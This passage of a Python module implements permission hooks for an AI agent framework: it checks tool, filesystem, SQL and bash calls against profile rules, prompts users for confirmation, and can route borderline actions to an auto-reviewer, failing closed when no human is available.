# Copyright 2025-present DatusAI, Inc.
# Licensed under the Apache License, Version 2.0.
# See http://www.apache.org/licenses/LICENSE-2.0 for details.

"""
Permission hooks for unified permission checking on all tools.

This module provides AgentHooks implementation that intercepts all tool calls
and performs permission checking before execution. It supports:
- Native Tools (db_tools, context_search_tools, filesystem_tools, etc.)
- MCP Tools (mcp.{server}.{tool})
- Skills (skills.{skill_name})

The hooks integrate with the InteractionBroker for async user interactions
when prompting users for permission confirmation.
"""

import asyncio
import hashlib
import json
import re
import weakref
from dataclasses import dataclass
from pathlib import Path
from typing import TYPE_CHECKING, Any, Callable, Dict, List, Optional, Set, Tuple

from agents.lifecycle import AgentHooks

from datus.cli.execution_state import InteractionBroker
from datus.schemas.interaction_event import InteractionEvent
from datus.tools.func_tool.fs_path_policy import PathAllowlist, PathZone, classify_path
from datus.tools.permission import review_registry
from datus.tools.permission.bash_classifier import BashClassifierContext
from datus.tools.permission.bash_rules import (
    BashDecisionSource,
    BashRuleDecision,
    BashSegmentDecision,
    evaluate_bash_command,
)
from datus.tools.permission.permission_config import PermissionLevel, classify_sql_kind
from datus.tools.registry.tool_registry import ToolRegistry
from datus.utils.constants import SQLType
from datus.utils.json_utils import to_pretty_str
from datus.utils.loggings import get_logger

if TYPE_CHECKING:
    from datus.tools.permission.auto_reviewer import AutoReviewer, AutoReviewVerdict
    from datus.tools.permission.bash_classifier import BashCommandClassifier
    from datus.tools.permission.permission_manager import PermissionManager

logger = get_logger(__name__)

# ``permissions.bash_commands.classifier`` is consulted on every bash ASK, so
# the migration hint is emitted once per process instead of once per command.
_LEGACY_CLASSIFIER_DEPRECATION_LOGGED = False

# Per-broker locks to serialize permission prompts within a single agent run.
#
# The lock exists so several parallel tool calls in one LLM turn don't fire
# multiple permission prompts at once. Those parallel calls all share the node's
# single ``InteractionBroker``, so the broker is the correct serialization
# scope.
#
# Keying by the running event loop instead (the previous design) is WRONG on a
# long-lived multi-session server: uvicorn runs every request on one shared
# loop, so a per-loop lock serializes prompts across *independent* sessions and
# sub-agents. Because the lock is held across the user-response ``await`` inside
# ``broker.request()``, while session A waits for its answer, sessions B/C/D
# block inside ``on_tool_start`` *before* reaching ``broker.request()`` — they
# emit the TOOL "processing" action (claude_model yields it before the gate) but
# never the INTERACTION event, so their clients hang with no prompt to answer.
#
# An ``asyncio.Lock`` binds to the loop of its first ``await`` and then raises
# "bound to a different event loop" if reused on another loop (the CLI creates a
# fresh loop per turn via ``chat_commands.py``). We therefore cache ``(loop,
# lock)`` per broker and rebuild when the loop changes, so a broker reused
# across CLI turns still gets a loop-correct lock.
_permission_prompt_locks: "weakref.WeakKeyDictionary[Any, Tuple[asyncio.AbstractEventLoop, asyncio.Lock]]" = (
    weakref.WeakKeyDictionary()
)
# Fallback locks for callers without a (weak-referenceable) broker, keyed by the
# running loop to preserve the legacy behavior in that narrow case.
_loop_fallback_locks: "weakref.WeakKeyDictionary[asyncio.AbstractEventLoop, asyncio.Lock]" = weakref.WeakKeyDictionary()


def _get_permission_prompt_lock(broker: Any = None) -> asyncio.Lock:
    """Return the prompt-serialization lock for ``broker`` on the running loop.

    Scoped per broker (i.e. per agent run / session) so concurrent sessions and
    sub-agents on a shared event loop never block each other's permission
    prompts. Falls back to a per-loop lock when ``broker`` is missing or not
    weak-referenceable.
    """
    loop = asyncio.get_running_loop()
    if broker is not None:
        try:
            entry = _permission_prompt_locks.get(broker)
            if entry is None or entry[0] is not loop:
                lock = asyncio.Lock()
                _permission_prompt_locks[broker] = (loop, lock)
                return lock
            return entry[1]
        except TypeError:
            # Broker is not weak-referenceable; fall through to a per-loop lock.
            pass
    lock = _loop_fallback_locks.get(loop)
    if lock is None:
        lock = asyncio.Lock()
        _loop_fallback_locks[loop] = lock
    return lock


# Scalar strings at or below this length (and free of newlines) render inline on
# the key line; anything longer moves into a fenced code block so the TUI's
# syntax highlighting + scroll/pager handle it instead of cramming it onto one
# line. Nothing is truncated — the InteractionApp already pages long content
# (Shift+Up/Down) and opens it in a pager (``v``).
_INLINE_ARG_MAX = 80

# A bash confirmation choice names the buckets/patterns it grants, up to this
# many; beyond that the label degrades to a count. The full per-sub-command
# breakdown always lives in the prompt body, which the TUI pages rather than
# truncates, so a long chain never hides what is being approved.
_MAX_LABELLED_SEGMENTS = 3


def _inline_code(text: str) -> str:
    """Wrap ``text`` in a markdown code span that survives backticks inside it.

    Bash commands routinely contain backticks (``echo `whoami```), which would
    otherwise close the span early and mangle the permission prompt. CommonMark
    lets a span use N backticks to hold a run of N-1, plus one space of padding
    when the content itself starts or ends with a backtick.
    """
    longest = max((len(run) for run in re.findall(r"`+", text)), default=0)
    fence = "`" * (longest + 1)
    pad = " " if text.startswith("`") or text.endswith("`") else ""
    return f"{fence}{pad}{text}{pad}{fence}"


def _format_tool_args_markdown(args: dict) -> str:
    """Render tool arguments as a readable markdown key/value block.

    Replaces the old single-line ``json.dumps`` + hard 200-char truncation,
    which mangled nested structures and cut SQL mid-statement. Rendering rules:

    * Scalars (short strings, ints, floats, bools, ``None``) render inline as
      ``**key:** `value` ``.
    * The ``sql`` argument and any multi-line / long string render in a fenced
      code block — ``sql`` for the SQL argument (so it is highlighted),
      language-less otherwise.
    * ``dict`` / ``list`` values render as pretty (2-space) JSON in a ```json
      block.

    Each argument is emitted as its own top-level paragraph / code block rather
    than nested under a list item, so ``RichMarkdown`` renders the fenced blocks
    unambiguously. Nothing is truncated.

    Returns an empty string for empty ``args`` so callers can skip the section.
    """
    if not args:
        return ""

    parts: List[str] = ["", "**Arguments**", ""]
    for key, value in args.items():
        if isinstance(value, (dict, list)):
            pretty = to_pretty_str(value) or "{}"
            parts.extend([f"**{key}:**", "", "```json", pretty, "```", ""])
        elif isinstance(value, str) and ("\n" in value or len(value) > _INLINE_ARG_MAX):
            lang = "sql" if key == "sql" else ""
            parts.extend([f"**{key}:**", "", f"```{lang}", value, "```", ""])
        else:
            parts.append(f"**{key}:** `{value}`")
    return "\n".join(parts)


class PermissionDeniedException(Exception):
    """Exception raised when a tool call is denied by permission rules."""

    def __init__(
        self,
        message: str,
        tool_category: str = "",
        tool_name: str = "",
        *,
        user_declined: bool = False,
        model_message: str | None = None,
    ):
        super().__init__(message)
        self.tool_category = tool_category
        self.tool_name = tool_name
        self.user_declined = user_declined
        self.model_message = message if model_message is None else model_message


@dataclass(frozen=True)
class FilesystemPolicy:
    """Per-node filesystem policy passed to :class:`PermissionHooks`.

    Carries the information the hook needs to run
    :func:`datus.tools.func_tool.fs_path_policy.classify_path` on every
    filesystem tool call. Leaving this ``None`` on construction keeps the
    old category/tool-level permission behavior (no zone-based overrides).

    ``strict`` mirrors :attr:`FilesystemFuncTool.strict` so the hook and the
    tool agree on what to do with ``EXTERNAL`` paths. When ``True``, the
    hook skips the broker prompt and delegates the denial to the
    filesystem tool, which returns ``FuncToolResult(success=0)`` with a
    "strict mode" error message. This matters for API / gateway surfaces with
    no interactive broker attached — prompting would hang the request,
    while raising would surface as an uncaught exception. The tool-level
    ``strict`` is still the source of truth; having the same flag in the
    policy lets the hook avoid prompting while preserving the normal
    tool-failure payload the caller already knows how to handle.
    """

    root_path: Path
    current_node: Optional[str]
    datus_home: Optional[Path] = None
    strict: bool = False
    # Per-session compact archive directory. When set, ``classify_path`` treats
    # this subtree of ``~/.datus/sessions/{project}/{session_id}/data`` as a
    # read-only WHITELIST anchor so the LLM can ``read_file`` archived tool I/O
    # without prompting. Stays ``None`` outside of agentic sessions (e.g. SaaS
    # request-scoped tools) — those paths then remain EXTERNAL.
    session_data_dir: Optional[Path] = None
    # Operator-configured roots outside the project root (``agent.filesystem
    # .allow_read`` / ``allow_write``). Must mirror what the tool was built
    # with, otherwise the hook would prompt (or fail) on a path the tool is
    # perfectly willing to write.
    allowlist: Optional[PathAllowlist] = None
    allowlist_provider: Optional[Callable[[], Optional[PathAllowlist]]] = None
    session_tmp_dir: Optional[Path] = None
    map_virtual_tmp: bool = False
    session_tmp_dir_provider: Optional[Callable[[], Optional[Path]]] = None


class CompositeHooks(AgentHooks):
    """Combines multiple AgentHooks into one.

    This class allows multiple hooks to be applied in sequence,
    enabling composition of permission hooks with other hooks
    (e.g., ValidationHook).
    """

    def __init__(self, hooks_list: List[Optional[AgentHooks]]):
        """Initialize with a list of hooks.

        Args:
            hooks_list: List of AgentHooks instances (None values are filtered out)
        """
        self.hooks_list = [h for h in hooks_list if h is not None]

    async def on_start(self, context, agent) -> None:
        """Called when agent starts."""
        for hooks in self.hooks_list:
            if hasattr(hooks, "on_start"):
                await hooks.on_start(context, agent)

    async def on_tool_start(self, context, agent, tool) -> None:
        """Called before a tool is executed."""
        for hooks in self.hooks_list:
            if hasattr(hooks, "on_tool_start"):
                await hooks.on_tool_start(context, agent, tool)

    async def on_tool_end(self, context, agent, tool, result) -> None:
        """Called after a tool completes."""
        for hooks in self.hooks_list:
            if hasattr(hooks, "on_tool_end"):
                await hooks.on_tool_end(context, agent, tool, result)

    async def on_llm_end(self, context, agent, response) -> None:
        """Called when LLM finishes a turn."""
        for hooks in self.hooks_list:
            if hasattr(hooks, "on_llm_end"):
                await hooks.on_llm_end(context, agent, response)

    async def on_end(self, context, agent, output) -> None:
        """Called when agent ends."""
        for hooks in self.hooks_list:
            if hasattr(hooks, "on_end"):
                await hooks.on_end(context, agent, output)


class PermissionHooks(AgentHooks):
    """AgentHooks implementation for unified permission checking on all tools.

    This class intercepts all tool calls and checks permissions before execution.
    It follows the existing tool classification structure:
    - Native Tools: Uses tool_registry to map tool_name -> category
    - MCP Tools: Parses "mcp__{server}__{tool}" format
    - Skills: Uses "skills" category with skill_name as pattern

    Example usage:
        permission_hooks = PermissionHooks(
            broker=interaction_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=tool_registry,
        )

        # Use in execution config
        config["hooks"] = CompositeHooks([existing_hooks, permission_hooks])
    """

    def __init__(
        self,
        broker: InteractionBroker,
        permission_manager: "PermissionManager",
        node_name: str,
        tool_registry: ToolRegistry,
        *,
        fs_policy: Optional[FilesystemPolicy] = None,
        enforce_method_denials: bool = False,
        non_interactive: bool = False,
        proxied_tool_names: Optional[Set[str]] = None,
        project_root: Optional[str] = None,
        export_workspace_root: Optional[str] = None,
        client_only_workspace: bool = False,
        config_mutable: bool = True,
        bash_classifier: Optional["BashCommandClassifier"] = None,
        auto_reviewer: Optional["AutoReviewer"] = None,
        review_context_provider: Optional[Callable[[], Dict[str, Any]]] = None,
    ):
        """Initialize the permission hooks.

        Args:
            broker: InteractionBroker for async user interactions
            permission_manager: PermissionManager for checking permissions
            node_name: Name of the current agentic node (e.g., "chat")
            tool_registry: Shared ToolRegistry instance (from AgenticNode)
            fs_policy: Optional per-node filesystem policy. When provided,
                ``filesystem_tools`` calls are routed through
                :func:`classify_path` first so ``EXTERNAL`` paths force a user
                prompt regardless of category rules, and ``HIDDEN`` paths fall
                through silently (the tool itself returns ``File not found``).
                Leaving this ``None`` preserves the old tool/category-level
                behavior for tests and legacy callers.
            enforce_method_denials: Restricted hosts may make method-level DENY
                rules authoritative before filesystem-zone, SQL, or proxy
                shortcuts. Skill dispatch still resolves its requested name.
            non_interactive: When ``True``, ``ASK`` permissions and EXTERNAL
                filesystem zones raise :class:`PermissionDeniedException`
                immediately instead of prompting the broker. Used by
                ``execution_mode="workflow"`` flows (``/bootstrap``, scheduler
                subagents, etc.) where there is no human in the loop and any
                ASK/EXTERNAL hit means the tool is outside the active profile's
                scope. ``DENY`` continues to raise as before.
            proxied_tool_names: Optional set of tool names that
                :func:`datus.tools.proxy.proxy_tool.apply_proxy_tools` wrapped
                with stdin-driven proxies. When provided, ``on_tool_start``
                skips permission checks for externally executed proxies — the
                external caller (e.g. ``print_mode`` stdin protocol) owns
                secondary confirmation. Server-side semantic plan writers
                still enforce permission rules before their preview review.
                Passing the same set reference held by the node lets late
                ``apply_proxy_tools`` invocations be observed without rebuilding
                the hook.
            project_root: Workspace root used to resolve a ``.sql`` file
                reference passed to ``execute_sql``. The SQL permission gate
                reads the file (same logic as the tool) so a read-only ``.sql``
                file auto-allows instead of prompting. ``None`` falls back to the
                current working directory. Also used as the write target for
                project-level bash allow grants (``.datus/config.yml``).
            config_mutable: Whether project configuration may be persisted.
                When ``False`` (for example, the multi-tenant API), permission
                prompts omit the project-level choice while retaining once and
                session approvals. Existing project grants supplied through
                ``AgentConfig`` still apply.
            export_workspace_root: Effective DB tool filesystem root for export
                SQL files. Does not change project-level permission grants.
            client_only_workspace: Files live on the client rather than the
                server, so export permissions must not inspect server files.
            bash_classifier: Optional LLM classifier for bash commands (reserved
                seam, see ``bash_classifier.py``). Consulted only when the
                static bash rules yield ASK with ``safety_forced=False``; a
                high-confidence ALLOW verdict auto-approves, anything else
                falls through to the normal confirmation prompt (fail closed).
            auto_reviewer: Shared, structured reviewer for bash/SQL actions
                that remain ASK after static rules and explicit grants.
            review_context_provider: Optional callback supplying bounded user
                messages, prior planned bash/SQL arguments, and environment
                metadata. Assistant prose and tool outputs must be excluded.
        """
        self.broker = broker
        self.permission_manager = permission_manager
        self.node_name = node_name
        self.tool_registry = tool_registry
        self.fs_policy = fs_policy
        self.enforce_method_denials = enforce_method_denials
        self.non_interactive = non_interactive
        self.proxied_tool_names = proxied_tool_names
        self.project_root = project_root
        self.sql_file_allowed = None
        self.config_mutable = bool(config_mutable)
        self.bash_classifier = bash_classifier
        self.auto_reviewer = auto_reviewer
        self.review_context_provider = review_context_provider
        self.export_workspace_root = export_workspace_root
        self.client_only_workspace = client_only_workspace

    def _auto_review_config(self, action_type: str, effective: Any, bash_rules: Any = None) -> Any:
        """Resolve the current profile's reviewer config plus legacy bash overrides."""
        from datus.tools.permission.permission_config import AutoReviewConfig

        config = getattr(effective, "auto_review", None) or AutoReviewConfig()
        if action_type != "bash" or bash_rules is None or "classifier" not in bash_rules.model_fields_set:
            return config

        # ``bash_commands.classifier`` was published as a reserved seam before
        # the shared reviewer existed. Keep it as a deprecated bash-only
        # override so existing configurations start working rather than break.
        global _LEGACY_CLASSIFIER_DEPRECATION_LOGGED
        if not _LEGACY_CLASSIFIER_DEPRECATION_LOGGED:
            _LEGACY_CLASSIFIER_DEPRECATION_LOGGED = True
            logger.warning(
                "permissions.bash_commands.classifier is deprecated and applies to bash only; "
                "migrate these settings to permissions.auto_review"
            )
        legacy = bash_rules.classifier
        values = config.model_dump()
        for field_name in legacy.model_fields_set:
            if field_name in {"enabled", "model", "confidence_threshold"}:
                values[field_name] = getattr(legacy, field_name)
        return AutoReviewConfig(**values)

    def _review_evidence(self) -> Dict[str, Any]:
        if self.review_context_provider is None:
            return {}
        try:
            evidence = self.review_context_provider()
            return evidence if isinstance(evidence, dict) else {}
        except Exception as exc:
            logger.warning("Failed to collect auto-review context; continuing with planned action only: %s", exc)
            return {}

    async def _review_ask_action(
        self,
        *,
        context: Any,
        action_type: str,
        action: Dict[str, Any],
        static_assessment: Dict[str, Any],
        effective: Any,
        bash_rules: Any = None,
    ) -> Tuple[Optional["AutoReviewVerdict"], Any]:
        """Run one review when enabled; callers apply the fail-closed fallback."""
        config = self._auto_review_config(action_type, effective, bash_rules)
        if not config.enabled or self.auto_reviewer is None:
            return None, config

        from datus.tools.permission.auto_reviewer import AutoReviewRequest

        evidence = self._review_evidence()
        # Node-supplied keys are merged FIRST: the hook owns the security
        # posture the reviewer must reason about, so a ``review_context_provider``
        # must never be able to relabel the profile, interactivity, or paths.
        provided_environment = evidence.get("environment")
        environment = {
            **(provided_environment if isinstance(provided_environment, dict) else {}),
            "cwd": self.project_root or ".",
            "project_root": self.project_root or ".",
            "node_name": self.node_name,
            "profile": getattr(self.permission_manager, "active_profile", None) or "unknown",
            "non_interactive": self.non_interactive,
        }
        request = AutoReviewRequest(
            action_type=action_type,
            action=action,
            environment=environment,
            static_assessment=static_assessment,
            trusted_user_messages=evidence.get("trusted_user_messages", []),
            prior_actions=evidence.get("prior_actions", []),
            direct_user_invocation=bool(getattr(context, "direct_user_invocation", False)),
        )
        return await self.auto_reviewer.review(request, config), config

    @staticmethod
    def _review_denial_detail(verdict: Optional["AutoReviewVerdict"], *, enabled: bool) -> str:
        if not enabled:
            return ""
        if verdict is None:
            return "AI review was unavailable or inconclusive"
        return (
            f"AI review classified the action as {verdict.risk_level.value} risk "
            f"with {verdict.user_authorization.value} user authorization: {verdict.rationale}"
        )

    @staticmethod
    def _record_review(
        context: Any,
        verdict: Optional["AutoReviewVerdict"],
        config: Any,
        outcome: str,
    ) -> None:
        """Publish a review outcome for the tool action this call will produce.

        Keyed by the SDK's ``tool_call_id`` so whoever builds the completed
        ``ActionHistory`` for the same call can stamp it into ``output`` (see
        ``review_registry``). Silent when review is disabled — the CLI must not
        claim a review happened when none did.
        """
        if not getattr(config, "enabled", False):
            return
        payload: Dict[str, Any] = {"outcome": outcome}
        if verdict is None:
            # No rationale to report — the renderer's "unavailable" marker says
            # it once; a canned sentence here would just repeat it on the row.
            payload["decision"] = "unavailable"
        else:
            payload.update(
                decision=verdict.decision.value,
                risk_level=verdict.risk_level.value,
                user_authorization=verdict.user_authorization.value,
                confidence=verdict.confidence,
                rationale=verdict.rationale,
            )
        review_registry.record(getattr(context, "tool_call_id", None), payload)

    @classmethod
    def is_permission_exempt_tool(cls, tool_name: str, category: str = "tools") -> bool:
        """Identify declared session channels shared by visibility and invocation checks.

        These tools only ask the user, manage the in-memory plan or return the
        current run's result. They authorize their own interaction and result
        identities and cannot touch project resources or expose direct endpoints.
        """
        from datus.tools.registry.capabilities import TOOL_CAPABILITIES

        capability = TOOL_CAPABILITIES.get(f"{category}.{tool_name}")
        return capability is not None and capability.access == "session"

    async def on_tool_start(self, context, agent, tool) -> None:
        """Recheck pending gates when this run's permission profile changes."""
        from datus.tools.permission.live_profile import LivePermissionProfile

        live = getattr(self.permission_manager, "live_profile", None)
        if not isinstance(live, LivePermissionProfile):
            return await self._check_tool_start(context, agent, tool)
        while True:
            generation, notification = live.watch()
            with live.bind_gate(generation):
                check = asyncio.create_task(self._check_tool_start(context, agent, tool))
            try:
                await asyncio.wait((check, notification), return_when=asyncio.FIRST_COMPLETED)
            finally:
                live.unwatch(notification)
                if not check.done():
                    if live.generation != generation:
                        check.cancel("permission_mode_changed")
                    else:
                        check.cancel()
                await asyncio.gather(check, return_exceptions=True)
            if live.generation == generation:
                return check.result()

    async def _check_tool_start(self, context, agent, tool) -> None:
        """Intercept ALL tool calls for permission checking.

        This method is called before each tool execution. It:
        1. Determines the tool category and pattern name
        2. Checks permission against the PermissionManager
        3. For DENY: raises PermissionDeniedException
        4. For ASK: prompts user via InteractionBroker, handles response
        5. For ALLOW: continues without interruption

        Args:
            context: Tool context with arguments
            agent: The agent instance
            tool: The tool being called

        Raises:
            PermissionDeniedException: If permission is denied or user rejects
        """
        tool_name = getattr(tool, "name", str(tool))

        # Session channels retain their own UX and permission exemption
        # on restricted hosts as well as ordinary CLI hosts.
        from datus.tools.registry.contracts import ToolDefinitionError, tool_definition

        try:
            definition = tool_definition(tool)
        except ToolDefinitionError:
            definition = None
        if (
            definition is not None
            and self.tool_registry.get(tool_name, definition.category) == definition.category
            and self.is_permission_exempt_tool(tool_name, definition.category)
        ):
            return

        # Restricted hosts narrow nodes to concrete methods. A zone/profile or
        # proxy shortcut cannot restore a method the host explicitly denied.
        if self.enforce_method_denials:
            category, pattern_name = self._get_category_and_pattern(tool_name, context)
            if self.permission_manager.check_permission(category, pattern_name, self.node_name) == PermissionLevel.DENY:
                raise PermissionDeniedException(
                    f"PERMISSION_DENIED: Tool '{tool_name}' ({category}) is blocked by restricted host permissions",
                    tool_category=category,
                    tool_name=pattern_name,
                )

        # External proxies own their permission handling. Semantic plans are
        # written server-side: their separate preview approval must not bypass
        # custom ASK/DENY rules.
        if (
            self.proxied_tool_names
            and tool_name in self.proxied_tool_names
            and tool_name != "write_semantic_model_plan_file"
        ):
            logger.debug("Tool '%s' is proxied; skipping permission check", tool_name)
            return

        # Get tool category and pattern name for permission checking
        category, pattern_name = self._get_category_and_pattern(tool_name, context)

        logger.debug(f"Permission check for tool '{tool_name}': category='{category}', pattern='{pattern_name}'")

        # Delegated Skill reads need both the validator's method permission
        # and the same path confirmation as a direct filesystem read.
        if category == "tools" and tool_name == "validate_skill" and self.fs_policy is not None:
            if self.permission_manager.check_permission(category, pattern_name, self.node_name) == PermissionLevel.DENY:
                raise PermissionDeniedException(
                    "PERMISSION_DENIED: Skill validation is blocked by method permissions",
                    tool_category=category,
                    tool_name=pattern_name,
                )
            await self._handle_filesystem_zone(context, tool_name, pattern_name, path_arg_name="skill_path")

        # Filesystem tools: zone-based policy overrides rules.
        #   INTERNAL/WHITELIST → bypass, HIDDEN → bypass (tool returns not-found),
        #   EXTERNAL → force ASK with a path-keyed session cache so approving
        #   /Users/foo/secret does not cascade to /Users/foo/other.
        semantic_file_tool = False
        if category == "semantic_tools":
            from datus.tools.func_tool.semantic_model_editing_tools import SemanticModelEditingTools

            semantic_file_tool = tool_name in SemanticModelEditingTools.all_tools_name()
        if self.fs_policy is not None and (category == "filesystem_tools" or semantic_file_tool):
            handled = await self._handle_filesystem_zone(context, tool_name, pattern_name)
            if handled:
                return

        # SQL execution and file export share the SQL permission boundary.
        #   The statement is classified into a fine-grained kind (insert/
        #   create/drop/...) whose class (read/write/destructive/unknown) is
        #   resolved against the profile's ``sql_statements`` ruleset: read
        #   auto-allows everywhere, write auto-allows under auto, destructive
        #   and unknown ASK (session cache bucketed per kind, project grants
        #   via ``.datus/config.yml`` sql_allow), dangerous bypass,
        #   non-interactive raise. A ``.sql`` file is resolved first; an
        #   unreadable file or unparseable text falls to unknown → ASK.
        if category == "db_tools" and tool_name in {"execute_sql", "export_query"}:
            handled = await self._handle_sql_permission(context, tool_name, pattern_name)
            if handled:
                return

        # bash_tools.bash: command-level gating overrides the coarse rule.
        #   deny patterns → raise; allow patterns / profile whitelist → bypass;
        #   everything else → ASK with a per-command-prefix session bucket and
        #   an optional project-level persist ("allow (project)"). Shell
        #   wrappers / metacharacters force ASK regardless of allow rules.
        #   Ruleset absent (e.g. dangerous profile) → fall through to the
        #   legacy coarse ``bash_tools.bash`` rule check below.
        if category == "bash_tools" and tool_name == "bash":
            handled = await self._handle_bash_permission(context, tool_name, pattern_name)
            if handled:
                return

        # Check permission
        permission = self.permission_manager.check_permission(category, pattern_name, self.node_name)

        if permission == PermissionLevel.DENY:
            logger.warning(f"Tool '{tool_name}' denied by permission rules")
            profile = getattr(self.permission_manager, "active_profile", None) or "unknown"
            raise PermissionDeniedException(
                (
                    f"PERMISSION_DENIED: Tool '{tool_name}' ({category}) is blocked by the "
                    f"'{profile}' permission profile. STOP retrying this tool — different "
                    "parameters will not change the outcome. The user can run /profile to open the "
                    "profile picker and choose an appropriate mode with the "
                    "arrow keys, or add a permission rule under "
                    "`permissions.rules` in agent.yml."
                ),
                tool_category=category,
                tool_name=pattern_name,
            )

        if permission == PermissionLevel.ASK:
            if self.non_interactive:
                profile = getattr(self.permission_manager, "active_profile", None) or "auto"
                logger.warning(
                    "Non-interactive mode: tool '%s' (%s) requires ASK confirmation under "
                    "profile '%s'; raising PermissionDeniedException instead of prompting.",
                    tool_name,
                    category,
                    profile,
                )
                raise PermissionDeniedException(
                    (
                        f"PERMISSION_DENIED: Tool '{tool_name}' ({category}) requires user "
                        f"confirmation but this flow runs non-interactively under the "
                        f"'{profile}' profile."
                    ),
                    tool_category=category,
                    tool_name=pattern_name,
                )

            # Check multiple cache keys (tool_name and pattern_name might differ)
            cache_keys = [
                f"{category}.{pattern_name}",
                f"{category}.{tool_name}",
                f"{category}.*",  # Wildcard approval for category
            ]

            for cache_key in cache_keys:
                if self.permission_manager._session_approvals.get(cache_key):
                    logger.debug(f"Tool '{tool_name}' already approved for session (cache_key: {cache_key})")
                    return

            # Use lock to prevent multiple prompts at once (for parallel tool
            # calls within THIS run). Scoped per broker so concurrent sessions
            # and sub-agents on a shared event loop don't serialize each other's
            # prompts (see ``_get_permission_prompt_lock``).
            async with _get_permission_prompt_lock(self.broker):
                # Re-check cache after acquiring lock (another prompt may have approved it)
                for cache_key in cache_keys:
                    if self.permission_manager._session_approvals.get(cache_key):
                        logger.debug(f"Tool '{tool_name}' approved while waiting for lock")
                        return

                # Request user confirmation via InteractionBroker
                approved = await self._request_user_confirmation(category, pattern_name, context, tool_name=tool_name)

                if not approved:
                    logger.info(f"User rejected tool '{tool_name}'")
                    raise PermissionDeniedException(
                        f"User rejected execution of '{tool_name}'",
                        tool_category=category,
                        tool_name=pattern_name,
                        user_declined=True,
                    )

                logger.info(f"User approved tool '{tool_name}'")

    # Subagents that author their own artifact tree (manifest.json,
    # queries/*, render/*.jsx, analysis/*) in one turn — usually 5-10 files
    # per run. Under ``normal`` profile the default ASK gate would prompt
    # the user for every single ``write_file`` / ``edit_file``, which
    # defeats the purpose: the artifact only makes sense as a whole and
    # the user reviews it via the rendered preview, not per-file diffs.
    # Mirror of ``_FS_DEPENDENT_NODES`` in ``datus.tools.proxy.proxy_tool``
    # (which exempts the same nodes from the IDE proxy round-trip). Clients
    # that prompt for tool approval should apply the same exception.
    _ARTIFACT_AUTOALLOW_NODES = frozenset({"gen_visual_report", "gen_visual_dashboard"})

    # Relative-to-project-root path prefixes the carve-out applies to.
    # Slug character class is loose on purpose — ``ARTIFACT_SLUG_PATTERN``
    # in ``datus.schemas.artifact_manifest`` is the source of truth and
    # may evolve; matching ``[^/]+`` keeps the carve-out in lockstep
    # without dragging the schema dep into this hook.
    _ARTIFACT_AUTOALLOW_PATH_RE = re.compile(r"^(?:reports|dashboards)/[^/]+/")

    async def _handle_filesystem_zone(
        self, context: Any, tool_name: str, pattern_name: str, *, path_arg_name: str = "path"
    ) -> bool:
        """Zone × profile × capability gating for filesystem access and semantic file edits.

        Returns ``True`` when the call has been fully handled (either allowed
        through or rejected) and ``False`` to let the normal category-level
        permission check run.

        Decision matrix (see plan: profile-aware filesystem permission):

        ============  ========================  ==============  ==============  ==============
        operation     zone                      normal          auto            dangerous
        ============  ========================  ==============  ==============  ==============
        read          INTERNAL / WHITELIST      bypass          bypass          bypass
        read          SESSION_TMP               bypass          bypass          bypass
        write         SESSION_TMP               rule lookup     rule lookup     rule lookup
        read          HIDDEN                    tool not-found  tool not-found  tool not-found
        read          EXTERNAL (interactive)    ASK(path bucket) ASK(path bucket) bypass
        read          EXTERNAL (strict)         tool fail       tool fail       tool fail
        read          EXTERNAL (non-interactive) raise          raise           raise
        write         INTERNAL                  rule lookup ASK bypass*         bypass
        write         WHITELIST (parent memory) tool reject     tool reject     tool reject
        write         HIDDEN                    tool not-found  tool not-found  tool not-found
        write         EXTERNAL (interactive)    ASK(path bucket) ASK(path bucket) bypass
        write         EXTERNAL (strict)         tool fail       tool fail       tool fail
        write         EXTERNAL (non-interactive) raise          raise           raise
        ============  ========================  ==============  ==============  ==============

        Key invariants:

        * ``non_interactive`` short-circuits ``dangerous`` — workflow flows must
          never silently write outside the project just because they happen to
          run under the dangerous profile.
        * OSI object deletes are the narrow exceptions to AUTO's INTERNAL write
          bypass: normal and auto both defer them to explicit ASK rules.
        * ``policy.strict`` short-circuits everything for EXTERNAL paths;
          callers without an interactive broker rely on the tool-layer fail.
        * WHITELIST writes are left to ``FilesystemFuncTool._read_only_reject``
          so the user doesn't waste an ASK click on a path the tool will refuse.
        """
        category = self.tool_registry.get(tool_name, "filesystem_tools")
        policy = self.fs_policy
        assert policy is not None  # guarded by caller
        args = self._parse_tool_args(context)
        # ``_parse_tool_args`` deliberately returns whatever the JSON decoder
        # produced, so malformed tool_arguments (list, string, number) would
        # otherwise blow up on ``.get()``. Treat non-object payloads as
        # "no path provided" and fall back to the category-level rule check.
        if not isinstance(args, dict):
            logger.debug(
                "Filesystem permission check received non-object tool arguments for %s: %r",
                tool_name,
                args,
            )
            return False
        path_arg = args.get(path_arg_name, "")
        if tool_name in {
            "edit_file",
            "upsert_osi_datasets",
            "delete_osi_datasets",
            "upsert_osi_metrics",
            "delete_osi_metrics",
            "delete_osi_semantic_model",
        } and (not isinstance(path_arg, str) or not path_arg.strip()):
            # The required path is validated by the tool; there is no file to authorize.
            return False
        try:
            from datus.tools.func_tool import bash_sandbox

            scratch = policy.session_tmp_dir_provider() if policy.session_tmp_dir_provider else policy.session_tmp_dir
            resolved = classify_path(
                path_arg,
                session_tmp_dir=scratch,
                map_virtual_tmp=bash_sandbox.maps_virtual_tmp(scratch)
                if policy.session_tmp_dir_provider
                else policy.map_virtual_tmp,
                root_path=policy.root_path,
                current_node=policy.current_node,
                datus_home=policy.datus_home,
                session_data_dir=policy.session_data_dir,
                allowlist=policy.allowlist_provider() if policy.allowlist_provider else policy.allowlist,
            )
        except Exception as e:
            logger.debug(f"classify_path failed for {tool_name} path={path_arg!r}: {e}")
            return False

        from datus.tools.registry.capabilities import tool_capability

        capability = tool_capability(f"{category}.{tool_name}")
        # Unknown operations must never inherit the internal-path read bypass.
        is_write = capability is None or capability.access != "read"
        profile = getattr(self.permission_manager, "active_profile", None) or "normal"

        if resolved.zone == PathZone.SESSION_TMP:
            # Writes must still honor profile rules and explicit node overrides.
            return not is_write and tool_name in {"read_file", "read_image", "glob", "grep"}

        if resolved.zone in (PathZone.INTERNAL, PathZone.WHITELIST):
            if (
                tool_name in {"delete_osi_metrics", "delete_osi_datasets", "delete_osi_semantic_model"}
                and (profile in {"normal", "auto"} or tool_name == "delete_osi_semantic_model")
                and resolved.zone == PathZone.INTERNAL
            ):
                logger.debug(
                    "Filesystem zone INTERNAL × OSI object delete × %s: deferring to rule lookup for %s",
                    profile,
                    resolved.display,
                )
                return False
            # INTERNAL × write × normal: fall through to rule lookup so the
            # category-level ``default=ASK`` (or any explicit ``filesystem_tools.write_file``
